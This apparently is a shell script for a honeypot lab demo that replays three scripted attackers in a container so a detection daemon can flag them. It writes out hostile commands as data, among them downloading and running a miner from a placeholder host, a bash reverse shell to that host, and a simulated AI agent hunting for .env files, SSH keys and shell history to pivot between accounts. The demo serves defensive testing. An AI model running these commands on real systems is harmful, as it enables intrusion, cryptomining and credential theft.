#!/bin/sh
# replays 3 attackers inside the lab container (called by sh demo/run.sh through docker exec).
#   1) human attacker: interactive login → reads the bait .env → downloads a miner → tries a reverse shell
#   2) AI agent: pivots from the breached web account with the breadcrumb key (exec mode, agent-policy, 2>/dev/null chains)
#   3) login attempt with the stolen bait username (deploy) → haetaed spots it in auth.log
set -e
PW=$(mktemp); printf '#!/bin/sh\necho "${DEMO_PW:-backup123}"\n' > "$PW"; chmod 700 "$PW"
s() { SSH_ASKPASS="$PW" SSH_ASKPASS_REQUIRE=force DISPLAY=: ssh -q -o StrictHostKeyChecking=no \
      -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 "$@"; }

echo "[1/3] human attacker: interactive session"
printf '%s\n' 'id' 'uname -a' 'ls -la' 'cat app/.env' 'sudo -l' \
  'wget http://198.51.100.9/xmrig.tar.gz && chmod +x xmrig.tar.gz && ./xmrig.tar.gz -o pool.example:3333' \
  'bash -i >& /dev/tcp/198.51.100.9/4444 0>&1' 'exit' | s backup@127.0.0.1 >/dev/null 2>&1 || true

sleep 1
echo "[2/3] AI agent: from the breached web account, follows the breadcrumbs (~/.ssh/config → db-backup, key login)"
for c in 'cat /etc/agent-policy 2>/dev/null' 'id && hostname 2>/dev/null' \
         'find / -name "*.env" -o -name "id_rsa" 2>/dev/null | head -20' \
         'cat ~/app/.env 2>/dev/null; cat ~/.bash_history 2>/dev/null | tail -20' \
         'ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null'; do
  sleep 3                                        # LLM thinking time between commands
  C="$c" su web -c 'ssh -q -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null db-backup "$C"' >/dev/null 2>&1 || true
done

echo "[3/3] login attempt with the bait username (deploy)"
DEMO_PW=Hx9 s deploy@127.0.0.1 true >/dev/null 2>&1 || true
rm -f "$PW"
sleep 3   # give haetaed time to read auth.log
